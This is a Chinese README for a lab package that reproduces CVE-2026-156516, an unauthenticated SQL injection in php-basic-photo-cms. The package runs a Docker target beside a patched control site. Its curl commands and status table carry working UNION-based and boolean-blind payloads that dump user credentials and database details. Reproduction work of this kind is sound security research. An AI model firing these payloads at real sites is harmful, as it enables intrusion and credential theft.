# php-basic-photo-cms 02746c9 —— CVE-2026-156516 复现交付

本目录是交付根目录：一个 `dahaltn/php-basic-photo-cms`（滚动发布，唯一 commit
`02746c9705225b92fa4177978a50f15ecaa2af74`）的单容器复现镜像（`role=repro`，同镜像内另带一个
按公告建议打补丁的修复版对照 vhost），以及 CVE-2026-156516（**未认证 SQL 注入**：`full_photo.php`
把 `$_GET['id']` 直接拼进 `SELECT * FROM photographs WHERE id={$id}`）的 PoC、抓包证据与复现报告。

- 交付契约：`MANIFEST.json`（镜像 digest、tar_sha256/tar_bytes、CVE 条目、nonce、PCAP 绑定）
- 漏洞报告：`REPORT-CVE-2026-156516.md`
- PoC：`poc/cve-2026-156516.py`；证据：`evidence/CVE-2026-156516.pcap`、`evidence/SHA256SUMS`、`evidence/MAP.tsv`
- 扩展检索：`docs/CVE-2026-156516-nvd-candidates.md`

## 状态

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-156516 | PASS | 230 | evidence/CVE-2026-156516.pcap | poc/cve-2026-156516.py | REPORT-CVE-2026-156516.md | unauth GET /full_photo.php?id=0 UNION SELECT 1,2,3,4,CONCAT('[LAB] ',username,':',password) FROM users LIMIT 1-- - renders '[LAB] tej:tej123'; LIMIT 1,1 -> '[LAB] test:test123'; GROUP_CONCAT dumps all three users; @@version:database() -> 'MariaDB 10.11.19...:tejgallery'; boolean-blind SUBSTRING(pw,1,1)='t' true / 'z' false work; 1=1 vs 1=2 control; patched site (prepared statement) blocks every payload and shows no blind oracle |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->

## 镜像

- 交付镜像 tag：`php-basic-photo-cms:02746c9`；digest：`sha256:fff03999add2d43e584b5fff1d385d935297f9ab03c3d7c78dcb29ce11519a25`
- 交付 tar：项目根 `php-basic-photo-cms_02746c9.tar`（校验和以 `MANIFEST.json` 的 `image.tar_sha256` /
  `image.tar_bytes` 为准，不留 `.tar.sha256`）
- 镜像内容（约 648 MB，单容器全栈）：
  - `debian:bookworm-slim` + `apache2` + `libapache2-mod-php8.2`（PHP 8.2.37）+ `php8.2-mysql`
    + `mariadb-server` 10.11.19（容器内数据目录 `/var/lib/mysql`，构建时已灌好 `tejgallery` 库）
  - 漏洞 vhost：`/var/www/html`（上游 commit `02746c9`，容器端口 80）
  - 修复版对照 vhost：`/var/www/html-fixed`（同上 + `fix-find-by-id.patch`：`DatabaseObject::find_by_id`
    改为 mysqli 预处理语句，`WHERE id=?` + `bind_param("i", $id)`，容器端口 8082）
  - 两棵树**共用同一个数据库 `tejgallery`**（`root`/`test`，沿用上游 `include/config.php`），
    唯一差异就是 `find_by_id` 的代码
  - 初始数据来自仓库内 `admin.zip` 的 `tejgallery.sql`：`users(5 tej/tej123, 6 test/test123,
    7 demo/demo123)`、`photographs(12..18)`、`comments`
- 构建文件与源码分析材料已归档到兄弟目录 `php-basic-photo-cms_build/`（不在交付目录内）。
- 镜像交付 tag 不含私有命名空间前缀；带前缀的本地 tag 由构建者本机决定（私有前缀不在交付件里写出）。

## 导入镜像

```bash
docker load -i php-basic-photo-cms_02746c9.tar
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | command grep -E '^php-basic-photo-cms:02746c9$' | head -1)
echo "$IMG"                                  # php-basic-photo-cms:02746c9
docker image inspect --format '{{.Id}}' "$IMG"   # 应等于 MANIFEST.json 的 image.digest
sha256sum php-basic-photo-cms_02746c9.tar        # 与 MANIFEST.json 的 image.tar_sha256 对照
```

## 启动

```bash
# 漏洞站点 + 修复版对照（两个相邻端口：P=漏洞(容器 80)，P+1=对照(容器 8082)）
docker rm -f pbpc-repro >/dev/null 2>&1 || true
docker run -d --name pbpc-repro \
    -p 127.0.0.1:18163:80 -p 127.0.0.1:18164:8082 php-basic-photo-cms:02746c9

# 等就绪（约 3–8 秒：MariaDB 启动 + Apache）
for i in $(seq 1 30); do
  a=$(curl -s --noproxy '*' -o /dev/null -w '%{http_code}' http://127.0.0.1:18163/index.php || true)
  b=$(curl -s --noproxy '*' -o /dev/null -w '%{http_code}' http://127.0.0.1:18164/index.php || true)
  [ "$a" = "200" ] && [ "$b" = "200" ] && break; sleep 1
done
docker logs pbpc-repro 2>&1 | tail -3
```

| 宿主端口（示例） | 容器端口 | 站点 | 角色 |
|---|---|---|---|
| 127.0.0.1:18163 | 80 | 上游 02746c9 | **漏洞目标** |
| 127.0.0.1:18164 | 8082 | 02746c9 + `fix-find-by-id.patch` | **修复版对照** |

- 端口可按需映射，但 **PoC 默认把对照站点当作 `target 端口+1`**（`--control` 可显式指定）。
- 若用 `-P`（每次随机端口），必须 `docker port pbpc-repro` 现查并给 PoC 传 `--control`。
- 数据库 `tejgallery`（`root`/`test`，仅容器内），数据烘进镜像；容器每次启动都是同一份初始状态
  （PoC 只读不写）。

## 一键验证

```bash
# 漏洞：未认证 UNION，users 表内容被回显到 caption
curl -sS --noproxy '*' 'http://127.0.0.1:18163/full_photo.php?id=0%20UNION%20SELECT%201,2,3,4,CONCAT(0x5b4c41425d20,username,0x3a,password)%20FROM%20users%20LIMIT%201--%20-' \
  | command grep -o '\[LAB\][^<]*'
#   -> [LAB] tej:tej123

# 对照（修复版，同 payload）-> 无输出（302 跳回 gallery）
curl -sS --noproxy '*' 'http://127.0.0.1:18164/full_photo.php?id=0%20UNION%20SELECT%201,2,3,4,CONCAT(0x5b4c41425d20,username,0x3a,password)%20FROM%20users%20LIMIT%201--%20-' \
  | command grep -c '\[LAB\]'
#   -> 0

# PoC（自包含，16 项断言，含漏洞触发与对照组）
python3 poc/cve-2026-156516.py --target http://127.0.0.1:18163 --control http://127.0.0.1:18164

# 正式证据（抓包 + nonce + 回写 MANIFEST；需先起环境）
bash "$KIT/scripts/repro-verify.sh" poc/cve-2026-156516.py \
     --target http://127.0.0.1:18163 --cve CVE-2026-156516 \
     --capture-filter "tcp port 18163 or tcp port 18164" --force --update-manifest
# 末行：REPRO_VERIFY: PASS
```

## 说明与偏差（诚实披露）

- 上游仓库只有 `02746c9` 一个 commit（`master` 即它，**未修复**）；"修复版对照"是本镜像按公告建议
  自行打的预处理补丁（`fix-find-by-id.patch`），不是上游发布版。
- 处于 PHP 8.2：公告的 PHP 7.4 实验里 `confirm_query()` 会把 SQL 报错与原始语句回显（错误回显型利用）；
  在 PHP 8.2 上 mysqli 默认抛 `mysqli_sql_exception`（HTTP 500），**没有错误回显**。本复现的成立依据是
  UNION 回显与布尔盲注（都已实测）。
- 两棵树都删除了 `include/function.php` 里的 `function __autoload()`（PHP 8.0 起声明它即致命错误；
  所有类本来就被 `include/include.php` 显式 require），这是唯一的 PHP 8 兼容改动，与漏洞无关。
- 账号口令均为上游 dump 里的实验弱口令（`tej/tej123` 等）；镜像为实验室用途，**严禁暴露到公网或不可信网络**。

## 扩展复现

见 `docs/CVE-2026-156516-nvd-candidates.md`（关键词 `php-basic-photo-cms`，来源 CPE，通道 `api+cveorg`）。
结果：命中 2 条 = 种子自身 + `CVE-2026-156517`；该候选被跳过（`other-product`：
候选 CPE 的 vendor/product 与种子 CPE 不同产品），`selected=0`，**未扩张**，因此没有追加候选三件套。
另外 NVD 网页搜索未解析出 CVE 链接（`source_errors: nvd-web`），由 NVD API + CVE.org 承接；
CVE.org 种子详情用于补全 CPE（警告见候选文档 JSON）。
